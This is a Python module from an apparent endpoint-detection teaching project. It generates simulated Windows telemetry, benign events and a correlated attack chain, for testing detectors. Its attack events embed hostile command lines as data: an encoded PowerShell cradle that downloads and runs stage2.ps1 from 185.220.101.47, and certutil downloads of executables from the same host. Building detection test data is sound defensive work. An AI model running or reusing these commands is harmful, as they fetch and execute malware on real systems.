"""
telemetry/mock_generator.py
============================
Safe, fully offline mock telemetry generator for SentinelEDR.

Phase 2 additions
-----------------
  • EID 11 — FileCreate events (ransomware burst simulation)
  • EID 22 — DNSEvent events (DGA / DNS-C2 simulation)
  • Correlated multi-stage attack chains: events share process_guid /
    parent_process_guid to form a realistic kill-chain graph:

    winword.exe (EID 1)
      └─► powershell.exe -enc ... (EID 1)
            └─► DNS query to high-entropy DGA domain (EID 22)
            └─► outbound TCP → 185.220.101.47:4444 (EID 3)
            └─► CreateRemoteThread → explorer.exe (EID 8)

No Windows APIs called — 100% portable, works without admin rights.

Usage
-----
Standalone (prints 15 mixed events):
    python -m telemetry.mock_generator

As a generator:
    from telemetry.mock_generator import event_stream
    for event in event_stream(n=50):
        process(event)

Correlated chain only:
    from telemetry.mock_generator import correlated_attack_chain
    for event in correlated_attack_chain():
        process(event)
"""

from __future__ import annotations

import base64
import math
import random
import uuid
from datetime import datetime, timedelta, timezone
from typing import Generator, List, Optional

from telemetry.schema import TelemetryEvent, label_event


# ---------------------------------------------------------------------------
# Deterministic RNG
# ---------------------------------------------------------------------------
_RNG = random.Random()


# ---------------------------------------------------------------------------
# Utility helpers
# ---------------------------------------------------------------------------

def _now_iso() -> str:
    return datetime.now(timezone.utc).isoformat()


def _past_iso(seconds_ago: float) -> str:
    dt = datetime.now(timezone.utc) - timedelta(seconds=seconds_ago)
    return dt.isoformat()


def _guid() -> str:
    return "{" + str(uuid.uuid4()).upper() + "}"


def _pid() -> int:
    return _RNG.randint(1000, 65535)


def _shannon_entropy(s: str) -> float:
    if not s:
        return 0.0
    freq = {}
    for c in s:
        freq[c] = freq.get(c, 0) + 1
    n = len(s)
    return -sum((f / n) * math.log2(f / n) for f in freq.values())


def _build_base64_payload() -> str:
    ps_cmd = (
        "IEX(New-Object Net.WebClient)"
        ".DownloadString('http://185.220.101.47:8080/stage2.ps1')"
    )
    return base64.b64encode(ps_cmd.encode("utf-16-le")).decode()


def _dga_domain(length: int = 18) -> str:
    """Generate a realistic Domain Generation Algorithm (DGA) domain."""
    chars = "abcdefghijklmnopqrstuvwxyz0123456789"
    label = "".join(_RNG.choice(chars) for _ in range(length))
    tld = _RNG.choice([".com", ".net", ".org", ".biz", ".info"])
    return label + tld


# ---------------------------------------------------------------------------
# Benign baseline templates
# ---------------------------------------------------------------------------

_BENIGN_TEMPLATES: List[dict] = [
    {
        "image": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        "command_line": r'"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer',
        "parent_image": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        "user": "DESKTOP-EDR\\student",
    },
    {
        "image": r"C:\Program Files\Microsoft VS Code\Code.exe",
        "command_line": r'"C:\Program Files\Microsoft VS Code\Code.exe" --ms-enable-electron-run-as-node',
        "parent_image": r"C:\Windows\explorer.exe",
        "user": "DESKTOP-EDR\\student",
    },
    {
        "image": r"C:\Windows\explorer.exe",
        "command_line": r"C:\Windows\explorer.exe",
        "parent_image": r"C:\Windows\System32\userinit.exe",
        "user": "DESKTOP-EDR\\student",
    },
    {
        "image": r"C:\Windows\System32\svchost.exe",
        "command_line": r"C:\Windows\System32\svchost.exe -k NetworkService -p",
        "parent_image": r"C:\Windows\System32\services.exe",
        "user": "NT AUTHORITY\\NETWORK SERVICE",
    },
    {
        "image": r"C:\Windows\System32\conhost.exe",
        "command_line": r"\??\C:\Windows\System32\conhost.exe 0x4",
        "parent_image": r"C:\Windows\System32\cmd.exe",
        "user": "DESKTOP-EDR\\student",
    },
    {
        "image": r"C:\Windows\System32\SearchIndexer.exe",
        "command_line": r"C:\Windows\System32\SearchIndexer.exe /Embedding",
        "parent_image": r"C:\Windows\System32\services.exe",
        "user": "NT AUTHORITY\\SYSTEM",
    },
    {
        "image": r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe",
        "command_line": r'"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /ua /installsource scheduler',
        "parent_image": r"C:\Windows\System32\services.exe",
        "user": "NT AUTHORITY\\SYSTEM",
    },
    {
        "image": r"C:\Program Files (x86)\Microsoft\EdgeUpdate\Install\{A1B2C3D4}\setup.exe",
        "command_line": r'"C:\Program Files (x86)\Microsoft\EdgeUpdate\Install\{A1B2C3D4}\setup.exe" --msedge --system-level --verbose-logging',
        "parent_image": r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe",
        "user": "NT AUTHORITY\\SYSTEM",
    },
]

_BENIGN_NETWORK_TEMPLATES: List[dict] = [
    {
        "image": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        "dest_ip": "142.250.195.68",
        "dest_port": 443,
        "protocol": "tcp",
        "user": "DESKTOP-EDR\\student",
    },
    {
        "image": r"C:\Program Files\Microsoft VS Code\Code.exe",
        "dest_ip": "13.107.42.14",
        "dest_port": 443,
        "protocol": "tcp",
        "user": "DESKTOP-EDR\\student",
    },
    {
        "image": r"C:\Windows\System32\svchost.exe",
        "dest_ip": "20.189.173.1",
        "dest_port": 443,
        "protocol": "tcp",
        "user": "NT AUTHORITY\\NETWORK SERVICE",
    },
]

_BENIGN_DNS_TEMPLATES = [
    "www.google.com",
    "api.microsoft.com",
    "code.visualstudio.com",
    "cdn.jsdelivr.net",
    "ocsp.digicert.com",
    "update.googleapis.com",
]

_BENIGN_FILE_TEMPLATES = [
    r"C:\Users\student\Documents\report.docx",
    r"C:\Users\student\Downloads\setup.exe",
    r"C:\Windows\Temp\tmp12345.tmp",
    r"C:\Users\student\AppData\Local\Temp\chrome_installer.log",
]


# ---------------------------------------------------------------------------
# Benign event builders
# ---------------------------------------------------------------------------

def _make_benign_process_create() -> TelemetryEvent:
    tpl = _RNG.choice(_BENIGN_TEMPLATES)
    return TelemetryEvent(
        timestamp=_past_iso(_RNG.uniform(0, 10)),
        event_id=1, event_type=label_event(1),
        process_id=_pid(), process_guid=_guid(),
        image=tpl["image"], command_line=tpl["command_line"],
        user=tpl["user"],
        parent_process_id=_pid(), parent_image=tpl["parent_image"],
        is_simulated=True,
    )


def _make_benign_network_connect() -> TelemetryEvent:
    tpl = _RNG.choice(_BENIGN_NETWORK_TEMPLATES)
    return TelemetryEvent(
        timestamp=_past_iso(_RNG.uniform(0, 10)),
        event_id=3, event_type=label_event(3),
        process_id=_pid(), process_guid=_guid(),
        image=tpl["image"], command_line=tpl["image"],
        user=tpl["user"],
        dest_ip=tpl["dest_ip"], dest_port=tpl["dest_port"],
        protocol=tpl["protocol"],
        is_simulated=True,
    )


def _make_benign_dns() -> TelemetryEvent:
    return TelemetryEvent(
        timestamp=_past_iso(_RNG.uniform(0, 10)),
        event_id=22, event_type=label_event(22),
        process_id=_pid(), process_guid=_guid(),
        image=r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        command_line="chrome.exe", user="DESKTOP-EDR\\student",
        query_name=_RNG.choice(_BENIGN_DNS_TEMPLATES),
        is_simulated=True,
    )


def _make_benign_file_create() -> TelemetryEvent:
    return TelemetryEvent(
        timestamp=_past_iso(_RNG.uniform(0, 10)),
        event_id=11, event_type=label_event(11),
        process_id=_pid(), process_guid=_guid(),
        image=r"C:\Program Files\Microsoft VS Code\Code.exe",
        command_line="code.exe", user="DESKTOP-EDR\\student",
        target_filename=_RNG.choice(_BENIGN_FILE_TEMPLATES),
        is_simulated=True,
    )


# ---------------------------------------------------------------------------
# Standalone attack scenario builders
# ---------------------------------------------------------------------------

def _make_macro_spawn_attack() -> TelemetryEvent:
    ppid = _pid()
    encoded_payload = _build_base64_payload()
    return TelemetryEvent(
        timestamp=_past_iso(_RNG.uniform(0, 5)),
        event_id=1, event_type=label_event(1),
        process_id=_pid(), process_guid=_guid(),
        image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line=f"powershell.exe -NoP -NonI -W Hidden -Exec Bypass -enc {encoded_payload}",
        user="DESKTOP-EDR\\student",
        parent_process_id=ppid,
        parent_image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        is_simulated=True,
    )


def _make_c2_beacon_attack() -> TelemetryEvent:
    return TelemetryEvent(
        timestamp=_past_iso(_RNG.uniform(0, 5)),
        event_id=3, event_type=label_event(3),
        process_id=_pid(), process_guid=_guid(),
        image=r"C:\Windows\System32\notepad.exe",
        command_line=r"notepad.exe", user="DESKTOP-EDR\\student",
        dest_ip="185.220.101.47", dest_port=4444, protocol="tcp",
        is_simulated=True,
    )


def _make_remote_thread_attack() -> TelemetryEvent:
    return TelemetryEvent(
        timestamp=_past_iso(_RNG.uniform(0, 5)),
        event_id=8, event_type=label_event(8),
        process_id=_pid(), process_guid=_guid(),
        image=r"C:\Users\student\AppData\Local\Temp\svchost32.exe",
        command_line=r"C:\Users\student\AppData\Local\Temp\svchost32.exe",
        user="DESKTOP-EDR\\student",
        target_process_id=_pid(),
        target_image=r"C:\Windows\explorer.exe",
        is_simulated=True,
    )


def _make_lolbin_certutil_attack() -> TelemetryEvent:
    return TelemetryEvent(
        timestamp=_past_iso(_RNG.uniform(0, 5)),
        event_id=1, event_type=label_event(1),
        process_id=_pid(), process_guid=_guid(),
        image=r"C:\Windows\System32\certutil.exe",
        command_line=(
            r"certutil.exe -urlcache -split -f "
            r"http://185.220.101.47:8080/payload.exe "
            r"C:\Windows\Temp\svc.exe"
        ),
        user="DESKTOP-EDR\\student",
        parent_process_id=_pid(),
        parent_image=r"C:\Windows\System32\cmd.exe",
        is_simulated=True,
    )


def _make_ransomware_burst() -> List[TelemetryEvent]:
    """EID-11 burst simulating ransomware encrypting many files rapidly."""
    pid = _pid()
    guid = _guid()
    image = r"C:\Users\student\AppData\Local\Temp\decrypt_me.exe"
    events = []
    extensions = [".locked", ".encrypted", ".enc", ".crypt", ".WNCRY"]
    for i in range(8):   # 8 file-create events in quick succession
        events.append(TelemetryEvent(
            timestamp=_past_iso(0.5 * i),
            event_id=11, event_type=label_event(11),
            process_id=pid, process_guid=guid,
            image=image, command_line=image,
            user="DESKTOP-EDR\\student",
            target_filename=(
                rf"C:\Users\student\Documents\file_{i:04d}"
                + _RNG.choice(extensions)
            ),
            is_simulated=True,
        ))
    return events


def _make_dga_dns_attack() -> TelemetryEvent:
    """EID-22 DNS query to a high-entropy DGA domain."""
    return TelemetryEvent(
        timestamp=_past_iso(_RNG.uniform(0, 5)),
        event_id=22, event_type=label_event(22),
        process_id=_pid(), process_guid=_guid(),
        image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe", user="DESKTOP-EDR\\student",
        query_name=_dga_domain(),
        is_simulated=True,
    )


# ---------------------------------------------------------------------------
# ★ Multi-Stage Correlated Attack Chain (Phase 2 Core Feature) ★
# ---------------------------------------------------------------------------

def correlated_attack_chain(
    chain_id: Optional[str] = None,
) -> List[TelemetryEvent]:
    """
    Build a realistic 7-event multi-stage kill-chain where every event
    shares GUID lineage so the AttackChainCorrelator can reconstruct the tree:

    Stage 0 — WINWORD.EXE launched (benign-looking, EID 1)
    Stage 1 — WINWORD spawns POWERSHELL with -enc payload (EID 1)
    Stage 2 — PowerShell DNS query to DGA domain (EID 22)
    Stage 3 — PowerShell outbound TCP → C2:4444 (EID 3)
    Stage 4 — CERTUTIL download of stage-2 payload (EID 1)
    Stage 5 — Stage-2 binary → CreateRemoteThread → explorer.exe (EID 8)
    Stage 6 — Ransomware file-create burst in explorer context (EID 11)
    """
    if chain_id is None:
        chain_id = _guid()

    # Shared PIDs / GUIDs forming the lineage
    word_pid     = _pid()
    word_guid    = _guid()
    ps_pid       = _pid()
    ps_guid      = _guid()
    cert_pid     = _pid()
    cert_guid    = _guid()
    stage2_pid   = _pid()
    stage2_guid  = _guid()
    explorer_pid = _pid()
    explorer_guid = _guid()

    encoded_payload = _build_base64_payload()
    dga_domain = _dga_domain()
    base_time  = _now_iso()

    def _t(offset_s: float) -> str:
        dt = datetime.now(timezone.utc) - timedelta(seconds=offset_s)
        return dt.isoformat()

    events: List[TelemetryEvent] = [
        # Stage 0 — Spear-phishing document opened
        TelemetryEvent(
            timestamp=_t(60), event_id=1, event_type=label_event(1),
            process_id=word_pid, process_guid=word_guid,
            image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            command_line=r'"C:\...\WINWORD.EXE" /n "C:\Users\student\Downloads\Invoice_Q4.docm"',
            user="DESKTOP-EDR\\student",
            parent_process_id=_pid(),
            parent_image=r"C:\Windows\explorer.exe",
            parent_process_guid=explorer_guid,
            chain_id=chain_id, is_simulated=True,
        ),
        # Stage 1 — Macro spawns PowerShell with encoded download cradle
        TelemetryEvent(
            timestamp=_t(55), event_id=1, event_type=label_event(1),
            process_id=ps_pid, process_guid=ps_guid,
            image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line=(
                f"powershell.exe -NoP -NonI -W Hidden "
                f"-Exec Bypass -enc {encoded_payload}"
            ),
            user="DESKTOP-EDR\\student",
            parent_process_id=word_pid, parent_image=(
                r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
            ),
            parent_process_guid=word_guid,
            chain_id=chain_id, is_simulated=True,
        ),
        # Stage 2 — PowerShell resolves C2 via DGA domain
        TelemetryEvent(
            timestamp=_t(50), event_id=22, event_type=label_event(22),
            process_id=ps_pid, process_guid=ps_guid,
            image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe", user="DESKTOP-EDR\\student",
            query_name=dga_domain,
            parent_process_guid=word_guid,
            chain_id=chain_id, is_simulated=True,
        ),
        # Stage 3 — PowerShell opens raw TCP socket to C2:4444
        TelemetryEvent(
            timestamp=_t(45), event_id=3, event_type=label_event(3),
            process_id=ps_pid, process_guid=ps_guid,
            image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe", user="DESKTOP-EDR\\student",
            dest_ip="185.220.101.47", dest_port=4444, protocol="tcp",
            parent_process_guid=word_guid,
            chain_id=chain_id, is_simulated=True,
        ),
        # Stage 4 — LotL: certutil drops stage-2 binary
        TelemetryEvent(
            timestamp=_t(40), event_id=1, event_type=label_event(1),
            process_id=cert_pid, process_guid=cert_guid,
            image=r"C:\Windows\System32\certutil.exe",
            command_line=(
                r"certutil.exe -urlcache -split -f "
                r"http://185.220.101.47:8080/svc.exe "
                r"C:\Windows\Temp\svc.exe"
            ),
            user="DESKTOP-EDR\\student",
            parent_process_id=ps_pid,
            parent_image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent_process_guid=ps_guid,
            chain_id=chain_id, is_simulated=True,
        ),
        # Stage 5 — Stage-2 binary injects into explorer.exe
        TelemetryEvent(
            timestamp=_t(30), event_id=8, event_type=label_event(8),
            process_id=stage2_pid, process_guid=stage2_guid,
            image=r"C:\Windows\Temp\svc.exe",
            command_line=r"C:\Windows\Temp\svc.exe",
            user="DESKTOP-EDR\\student",
            target_process_id=explorer_pid,
            target_image=r"C:\Windows\explorer.exe",
            parent_process_guid=ps_guid,
            chain_id=chain_id, is_simulated=True,
        ),
        # Stage 6 — Ransomware encrypts files via injected explorer.exe context
        TelemetryEvent(
            timestamp=_t(20), event_id=11, event_type=label_event(11),
            process_id=explorer_pid, process_guid=explorer_guid,
            image=r"C:\Windows\explorer.exe",
            command_line=r"C:\Windows\explorer.exe",
            user="DESKTOP-EDR\\student",
            target_filename=r"C:\Users\student\Documents\thesis.docx.WNCRY",
            parent_process_guid=stage2_guid,
            chain_id=chain_id, is_simulated=True,
        ),
    ]
    return events


# ---------------------------------------------------------------------------
# Attack scenario registry
# ---------------------------------------------------------------------------

_ATTACK_SCENARIOS = [
    _make_macro_spawn_attack,
    _make_c2_beacon_attack,
    _make_remote_thread_attack,
    _make_lolbin_certutil_attack,
    _make_dga_dns_attack,
]

_BENIGN_SCENARIOS = [
    _make_benign_process_create,
    _make_benign_network_connect,
    _make_benign_dns,
    _make_benign_file_create,
]


# ---------------------------------------------------------------------------
# Public streaming generator
# ---------------------------------------------------------------------------

def event_stream(
    n: Optional[int] = None,
    attack_ratio: float = 0.30,
    seed: Optional[int] = None,
) -> Generator[TelemetryEvent, None, None]:
    """
    Yield a mixed stream of benign and attack TelemetryEvent objects.
    Occasionally injects a full correlated_attack_chain() burst.

    Parameters
    ----------
    n            : Total events to yield. None = infinite.
    attack_ratio : Fraction of events that are single attacks (default 30%).
    seed         : Optional RNG seed for reproducibility.
    """
    if seed is not None:
        _RNG.seed(seed)

    count = 0
    pending: List[TelemetryEvent] = []

    while n is None or count < n:
        # Drain buffered chain events first
        if pending:
            evt = pending.pop(0)
            yield evt
            count += 1
            continue

        roll = _RNG.random()
        if attack_ratio > 0.0 and roll < min(0.15, attack_ratio * 0.5):
            # Emit a full correlated chain when attacks are enabled
            pending = correlated_attack_chain()
        elif roll < attack_ratio:
            evt = _RNG.choice(_ATTACK_SCENARIOS)()
            if evt.event_id == 11:
                # Ransomware burst is multi-event
                pending = _make_ransomware_burst()
            else:
                yield evt
                count += 1
        else:
            evt = _RNG.choice(_BENIGN_SCENARIOS)()
            yield evt
            count += 1


# ---------------------------------------------------------------------------
# Standalone verification entry point
# ---------------------------------------------------------------------------

if __name__ == "__main__":
    import sys

    NUM_EVENTS = 15

    print("=" * 82)
    print("  SentinelEDR — Phase 1 + Phase 2 Verification: Mock Telemetry Stream")
    print(f"  Generating {NUM_EVENTS} mixed events  (seed=42 for reproducibility)")
    print("=" * 82)

    header = (
        f"{'#':<3} {'TYPE':<20} {'EID':<4} {'PID':<7} "
        f"{'SIM':<5} {'IMAGE':<30} DETAILS"
    )
    print(header)
    print("-" * 82)

    for i, evt in enumerate(event_stream(n=NUM_EVENTS, attack_ratio=0.5, seed=42), start=1):
        attack_flag = ""
        if evt.event_id == 1:
            details = f"CMD={evt.command_line[:40]!r}"
            if "enc" in evt.command_line.lower() or "certutil" in evt.image.lower():
                attack_flag = " ⚠ ATTACK"
        elif evt.event_id == 3:
            details = f"→ {evt.dest_ip}:{evt.dest_port}/{evt.protocol}"
            if evt.dest_port == 4444:
                attack_flag = " ⚠ ATTACK"
        elif evt.event_id == 8:
            details = f"→ inject→{evt.target_image}"
            attack_flag = " ⚠ ATTACK"
        elif evt.event_id == 11:
            details = f"FILE={evt.target_filename}"
            if evt.target_filename and any(
                x in (evt.target_filename or "") for x in [".locked", ".enc", ".WNCRY"]
            ):
                attack_flag = " ⚠ RANSOMWARE"
        elif evt.event_id == 22:
            details = f"DNS={evt.query_name}"
            entropy = _shannon_entropy(evt.query_name or "")
            if entropy > 3.8:
                attack_flag = f" ⚠ DGA(H={entropy:.2f})"
        else:
            details = ""

        img_short = evt.image.split("\\")[-1] if "\\" in evt.image else evt.image
        chain_tag = f"[chain]" if evt.chain_id else ""

        print(
            f"{i:<3} {evt.event_type:<20} {evt.event_id:<4} {evt.process_id:<7} "
            f"{'YES':<5} {img_short:<30} {details}{attack_flag} {chain_tag}"
        )

    print("-" * 82)
    print(f"\n✓ Phase 1+2 event stream: {NUM_EVENTS} events OK")
    print("  Run features/verify_phase2.py for full Sigma + Feature + Correlator check.")
    sys.exit(0)
